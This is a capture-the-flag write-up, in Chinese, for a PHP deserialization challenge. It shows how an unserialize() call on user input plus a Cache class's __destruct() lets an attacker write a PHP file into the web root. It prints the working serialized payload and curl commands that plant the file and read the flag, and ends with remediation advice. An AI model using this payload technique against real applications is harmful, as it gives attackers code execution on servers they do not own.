# ezcache — writeup

## TL;DR

```bash
python3 exploit/solve.py --url http://TARGET
# flag{...}
```

## 1. 读代码

`src/index.php` 只有一行值得看：

```php
$cache = @unserialize(base64_decode((string)$_GET['data'], true));
```

用户输入直接进 `unserialize()`，没有 `allowed_classes`，所以任何已定义类的
魔术方法都会被执行。

`src/lib/Cache.php` 是项目里唯一的类：

```php
class Cache
{
    public $key = 'default';
    public $value = '';

    public function __destruct()
    {
        $path = CACHE_DIR . $this->key . '.php';   // CACHE_DIR = /var/www/html/cache/
        @file_put_contents($path, $this->value);
    }
}
```

两个属性都是 `public`：`key` 决定文件名，`value` 决定文件内容。`__destruct()`
在请求结束时自动执行，`index.php` 根本不需要调用任何方法。

## 2. 构造对象

`CACHE_DIR` 在 Apache 的文档根目录里，写进去的 `.php` 可以直接访问：

| 属性 | 值 |
| --- | --- |
| `key` | `shell` |
| `value` | `<?php echo file_get_contents('/flag');` |

```php
O:5:"Cache":2:{s:3:"key";s:5:"shell";s:5:"value";s:38:"<?php echo file_get_contents('/flag');";}
```

序列化字符串里的长度必须按**字节**算，手工改内容时最容易在这里翻车。

```bash
PAYLOAD=$(printf '%s' 'O:5:"Cache":2:{s:3:"key";s:5:"shell";s:5:"value";s:38:"<?php echo file_get_contents('"'"'/flag'"'"');";}' | base64 -w0)
curl -s "http://TARGET/?data=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAYLOAD")"
# cache warmed
curl -s http://TARGET/cache/shell.php
# flag{...}
```

## 3. flag 从哪来

容器启动时 entrypoint 把平台下发的动态 flag 写进去：

```sh
printf '%s\n' "$GZCTF_FLAG" > /flag
chmod 0444 /flag
```

`0444` 全局可读，`www-data` 直接能读，不需要提权。每个队伍拿到的
`GZCTF_FLAG` 不同，所以 flag 也不一样。

## 4. 修复

```php
// 1) 不要反序列化用户输入
$cache = json_decode($raw, true, 512, JSON_THROW_ON_ERROR);

// 2) 如果非要反序列化，限制类并校验落地路径
$cache = unserialize($raw, ['allowed_classes' => [Cache::class]]);
$path = realpath(CACHE_DIR) . '/' . basename($this->key) . '.php';

// 3) 缓存目录不要放在文档根目录里
```